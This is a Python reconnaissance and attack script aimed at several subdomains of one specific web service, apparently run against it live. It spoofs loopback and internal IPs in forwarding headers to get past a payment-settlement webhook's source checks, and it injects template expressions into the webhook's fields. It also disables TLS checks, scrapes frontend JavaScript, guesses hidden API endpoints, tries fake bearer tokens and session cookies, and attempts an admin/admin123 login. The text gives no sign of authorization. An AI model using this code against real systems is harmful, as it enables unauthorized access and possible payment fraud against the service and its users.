#!/usr/bin/env python3
import json, ssl, time, urllib.request, urllib.error, os

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def req(url, method="GET", body=None, extra=None, timeout=25):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    host = url.split("/")[2]
    h["Origin"] = "https://" + host
    h["Referer"] = "https://" + host + "/"
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body).encode(); h["Content-Type"]="application/json"
        elif isinstance(body, str):
            body = body.encode(); h["Content-Type"]="application/json"
    if extra: h.update(extra)
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    t=time.time()
    try:
        resp = urllib.request.urlopen(r, timeout=timeout, context=ctx)
        b = resp.read(400000); code=resp.status; hd=dict(resp.headers)
    except urllib.error.HTTPError as e:
        code=e.code; hd=dict(e.headers or {})
        try: b=e.read(400000)
        except Exception: b=b""
    except Exception as e:
        return {"code":0,"err":str(e)[:120],"dt":round(time.time()-t,1),"body":b"","ct":""}
    return {"code":code,"dt":round(time.time()-t,1),"body":b,"ct":hd.get("Content-Type","")}

def log(*a): print(*a, flush=True)

def show(label, url, method="GET", body=None, extra=None, maxlen=400):
    r = req(url, method, body, extra)
    t = r["body"].decode("utf-8","replace")
    log("=== %s %s %s -> %s len=%s dt=%s" % (label, method, url, r["code"], len(r["body"]), r["dt"]))
    log(t[:maxlen].replace("\n","\\n"))
    return r

G="https://g.hotkey.top"; K="https://k.hotkey.top"
W=G+"/api/webhooks/bgg/settlement"
BODY={"bgg_member_id":"1","amount":1,"username":"{{7*7}}","message":"${7*7}"}
show("wh-xff-127", W, "POST", BODY, {"X-Forwarded-For":"127.0.0.1"})
show("wh-xff-10", W, "POST", BODY, {"X-Forwarded-For":"10.0.0.1"})
show("wh-xreal-127", W, "POST", BODY, {"X-Real-IP":"127.0.0.1"})
show("wh-cf-127", W, "POST", BODY, {"CF-Connecting-IP":"127.0.0.1","True-Client-IP":"127.0.0.1"})
show("wh-xff-chain", W, "POST", BODY, {"X-Forwarded-For":"127.0.0.1, 8.8.8.8, 10.0.0.1","X-Real-IP":"127.0.0.1"})
show("wh-slash", W+"/", "POST", BODY)
show("wh-opt", W, "OPTIONS")
show("wh-get", W)
# k.hotkey.top notification config assets (full -> assets dir)
for a in ["UploadNotificationConfig-BSJT7Qw9.js","AnnouncementManagement-BrqA4G0-.js"]:
    r=req(K+"/assets/"+a)
    log("ASSET", a, r["code"], len(r["body"]))
    if r["code"]==200 and r["body"]:
        os.makedirs("assets", exist_ok=True)
        open("assets/"+a,"wb").write(r["body"])
        open("assets/"+a+".b64","w").write(__import__("base64").b64encode(r["body"]).decode())
# any other k notification-ish chunks guessed names
for a in ["ApiKeys-CO9JxB2E.js"]:
    r=req(K+"/assets/"+a)
    log("ASSET", a, r["code"], len(r["body"]))
# k api auth probing: Bearer vks_test
show("k-bearer-test", K+"/api/settings/notifications", "GET", None, {"Authorization":"Bearer vks_test"})
show("k-cookie-test", K+"/api/me", "GET", None, {"Cookie":"session=test"})
# g: probe template-ish endpoints guessing
for p in ["/api/notification-settings","/api/notification/config","/api/webhook-settings/test","/api/settings/notifications/preview","/api/announcement/preview"]:
    show("g-guess", G+p)
# anti: templates
show("anti-tpl-opt", "https://anti.hotkey.top/api/templates", "OPTIONS")
show("anti-login", "https://anti.hotkey.top/api/auth/login", "POST", {"username":"admin","password":"admin123"})
log("DONE2")
